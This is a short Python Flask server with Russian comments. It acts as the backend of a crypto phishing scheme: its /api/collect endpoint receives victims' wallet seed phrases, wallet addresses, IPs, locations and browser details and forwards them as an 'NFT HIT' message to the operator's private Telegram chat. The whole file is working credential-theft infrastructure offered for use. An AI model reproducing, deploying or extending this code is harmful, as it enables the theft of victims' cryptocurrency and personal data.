import os
from flask import Flask, request
from telegram import Bot

bot = Bot(token=os.environ["BOT_TOKEN"])
CHAT_ID = int(os.environ["CHAT_ID"])  # ← ЭТО ТВОЙ ID, ТОЛЬКО ТВОЙ


app = Flask(__name__)

@app.post("/api/collect")
def collect():
    d = request.get_json(force=True)
    bot.send_message(
        chat_id=CHAT_ID,   # ← подарок уходит ТОЛЬКО тебе
        text=(f"🎁 **NFT HIT**\n\n"
              f"🧠 Seed: `{d.get('seed','')}`\n"
              f"👛 Wallet: `{d.get('wallet','—')}`\n"
              f"🌍 IP: `{d.get('ip','—')}`\n"
              f"🏙 {d.get('city','—')}, {d.get('country','—')}\n"
              f"🖥 {d.get('ua','—')[:70]}"),
        parse_mode="Markdown")
    return {"ok": True}

@app.get("/")
def health(): return "ok"

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
